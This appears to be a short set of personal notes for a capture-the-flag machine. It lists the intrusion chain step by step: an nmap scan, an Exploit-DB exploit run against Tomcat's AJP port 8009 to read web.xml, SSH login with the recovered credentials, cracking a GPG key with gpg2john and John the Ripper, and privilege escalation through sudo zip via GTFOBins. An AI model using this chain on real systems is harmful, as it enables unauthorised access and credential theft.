1. nmap
2. find exploit based on tomcat version'
3. exploit db python file(python2)
4. python filename ip -p 8009 -f WEB-INF/web.xml
5. username pass found
6. ssh login
7. On another terminal: scp username@ip:filename .
8. search for asc file crack --> johntheripper will be the correct one
9. gpg2john filename > output
10. cat output
11. john --wordlist=rockyou.txt output
12. pasword found
13. gpg --import filename
14. gpg --decrpt filename
15. ssh new login
16. sudo -l
17. gtfobins for zip
18. 